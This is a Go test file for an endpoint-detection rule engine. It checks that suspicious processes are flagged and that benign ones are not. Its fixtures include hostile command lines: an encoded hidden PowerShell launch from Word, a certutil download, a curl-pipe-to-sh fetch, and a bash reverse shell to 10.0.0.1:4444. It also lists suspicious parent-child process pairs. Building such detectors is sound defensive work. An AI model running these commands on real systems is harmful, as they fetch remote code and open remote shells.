package detect

import (
	"testing"

	"github.com/huntandharden/OverTop/internal/hal"
)

func ids(fs []Finding) map[string]bool {
	m := map[string]bool{}
	for _, f := range fs {
		m[f.RuleID] = true
	}
	return m
}

func TestEvaluate(t *testing.T) {
	procs := []hal.ProcessSnapshot{
		{PID: 1, Name: "WINWORD.EXE", ExePath: `C:\Program Files\Office\WINWORD.EXE`},
		{PID: 2, PPID: 1, Name: "powershell.exe", ExePath: `C:\Windows\System32\powershell.exe`,
			CommandLine: `powershell -nop -w hidden -enc SQBFAFgAKABOAGUAdwAtAE8AYgBqAGUAYwB0AA==`},
		{PID: 3, PPID: 9, Name: "certutil.exe", CommandLine: "certutil -urlcache -f http://x/a.exe a.exe"},
		{PID: 4, PPID: 1, Name: "notepad.exe", CommandLine: "notepad a.txt"},
		{PID: 5, Name: "bash", CommandLine: "bash -c 'curl http://x | sh'"},
		{PID: 6, Name: "svc", ExePath: `C:\Users\u\AppData\Local\Temp\svc.exe`},
		{PID: 7, Name: "bash", CommandLine: "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1"},
	}
	got := ids(Evaluate(procs, DefaultRules()))
	for _, want := range []string{"ot-office-shell", "ot-ps-encoded", "ot-certutil-download", "ot-curl-pipe-sh", "ot-exec-userdir", "ot-reverse-shell"} {
		if !got[want] {
			t.Errorf("missing %s (got %v)", want, got)
		}
	}
	// Benign: notepad under Office, and a plain shell, must not fire.
	for _, f := range Evaluate(procs, DefaultRules()) {
		if f.PID == 4 {
			t.Errorf("false positive on notepad: %+v", f)
		}
	}
	if fs := Evaluate([]hal.ProcessSnapshot{{PID: 1, Name: "bash", CommandLine: "bash"}}, DefaultRules()); len(fs) != 0 {
		t.Errorf("plain bash flagged: %+v", fs)
	}
	// High confidence sorts first.
	fs := Evaluate(procs, DefaultRules())
	if fs[0].Confidence != High {
		t.Errorf("not sorted by confidence: %+v", fs[0])
	}
}

func TestEmptyRuleNeverMatchesEverything(t *testing.T) {
	if fs := Evaluate([]hal.ProcessSnapshot{{PID: 1, Name: "x"}}, []Rule{{ID: "empty"}}); len(fs) != 0 {
		t.Fatal("rule with no conditions matched")
	}
}

func TestParentChildRules(t *testing.T) {
	cases := []struct {
		parent, child, want string
	}{
		{"chrome.exe", "cmd.exe", "ot-browser-shell"},
		{"wscript.exe", "rundll32.exe", "ot-scripthost-lolbin"},
		{"WmiPrvSE.exe", "powershell.exe", "ot-wmi-spawn"},
		{"taskhostw.exe", "cmd.exe", "ot-taskeng-shell"},
		{"nginx", "sh", "ot-webserver-shell"},
		{"w3wp.exe", "cmd.exe", "ot-webserver-shell"},
		{"postgres", "bash", "ot-sql-shell"},
		{"lsass.exe", "cmd.exe", "ot-lsass-child"},
	}
	for _, c := range cases {
		procs := []hal.ProcessSnapshot{{PID: 1, Name: c.parent}, {PID: 2, PPID: 1, Name: c.child}}
		if !ids(Evaluate(procs, DefaultRules()))[c.want] {
			t.Errorf("%s -> %s: want %s", c.parent, c.child, c.want)
		}
	}
	// Benign: browser spawning its own helper, nginx spawning nginx.
	procs := []hal.ProcessSnapshot{{PID: 1, Name: "chrome.exe"}, {PID: 2, PPID: 1, Name: "chrome.exe"}, {PID: 3, PPID: 1, Name: "nginx"}}
	if fs := Evaluate(procs, DefaultRules()); len(fs) != 0 {
		t.Errorf("false positives: %+v", fs)
	}
}
